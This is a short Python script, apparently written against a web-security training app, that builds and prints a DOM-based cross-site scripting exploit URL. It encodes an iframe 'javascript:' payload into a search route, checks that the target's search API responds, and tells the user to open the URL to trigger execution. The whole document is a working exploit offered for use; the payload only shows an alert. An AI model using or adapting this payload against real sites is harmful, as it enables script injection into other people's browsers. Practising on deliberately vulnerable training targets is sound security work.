import urllib.parse
import requests

BASE_URL = "https://herokuapp.com"
XSS_PAYLOAD = "<iframe src=\"javascript:alert('XSS')\">"

encoded_payload = urllib.parse.quote(XSS_PAYLOAD)
exploit_url = f"{BASE_URL}/#/search?q={encoded_payload}"

print("[*] Generating DOM-Based XSS Exploit URL...\n")
print(f"[+] Payload     : {XSS_PAYLOAD}")
print(f"[+] Exploit URL : {exploit_url}")

response = requests.get(f"{BASE_URL}/rest/products/search?q=apple")
if response.status_code == 200:
    print("[+] Target search API is reachable (Status: 200 OK). Open the Exploit URL in a browser to trigger execution.")

